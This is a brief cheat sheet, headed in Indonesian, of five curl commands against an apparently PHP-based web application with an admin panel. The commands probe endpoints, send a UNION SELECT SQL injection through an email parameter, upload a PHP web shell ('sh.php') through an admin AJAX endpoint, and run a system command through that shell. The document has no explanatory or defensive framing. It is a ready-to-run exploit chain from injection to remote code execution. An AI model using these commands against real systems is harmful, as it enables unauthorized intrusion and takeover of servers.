# Dork (≤25 baris)
- `for p in "index.php?email=" "admin/ajax.php?action=save_menu" "admin/index.php?page=menu"; do curl -s -o /dev/null -w "$p %{http_code}\n" "http://$H/$p"; done`
- `curl -s "$U?email=a%27%20UNION%20SELECT%201,@@version--%20-" | tail -2`
- `curl -s -D- -o /dev/null "$U/admin/ajax.php" | grep -i content-type`
- `curl -s -F "img=@sh.php" "$U/admin/ajax.php"`
- `curl -s "$U/uploads/sh.php?c=id"`
